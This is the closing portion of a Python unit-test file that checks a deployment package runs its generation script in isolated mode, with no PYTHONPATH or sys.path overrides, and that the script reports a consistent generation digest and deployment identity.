            "RUN python3 -I -B /app/ambush-assurance/generation.py >/dev/null",
            dockerfile,
        )

    def test_activation_generation_and_runtime_identity_have_no_pythonpath_shadow_seam(
        self,
    ) -> None:
        runbook = (PACKAGE_ROOT / "RULESETS.md").read_text(encoding="utf-8")
        self.assertNotIn("PYTHONPATH=", runbook)
        self.assertIn("python3 -I -B ambush-assurance/generation.py", runbook)
        for relative in (
            "rulesets/render_app_ruleset.py",
            "rulesets/render_branch_protection.py",
            "rulesets/verify_railway_effective_config.py",
        ):
            with self.subTest(relative=relative):
                source = (PACKAGE_ROOT / relative).read_text(encoding="utf-8")
                self.assertNotIn("sys.path.insert", source)

        expected_deployment = "12345678-1234-1234-1234-123456789abc"
        environment = os.environ.copy()
        environment["RAILWAY_DEPLOYMENT_ID"] = expected_deployment
        plain = subprocess.run(
            [sys.executable, "-I", "-B", str(PACKAGE_ROOT / "generation.py")],
            check=True,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        runtime = subprocess.run(
            [
                sys.executable,
                "-I",
                "-B",
                str(PACKAGE_ROOT / "generation.py"),
                "--runtime-identity",
            ],
            check=True,
            env=environment,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        self.assertEqual(plain.stdout.strip(), generation.generation_digest())
        self.assertEqual(
            json.loads(runtime.stdout),
            {
                "deployment_id": expected_deployment,
                "generation": generation.generation_digest(),
            },
        )


if __name__ == "__main__":
    unittest.main()
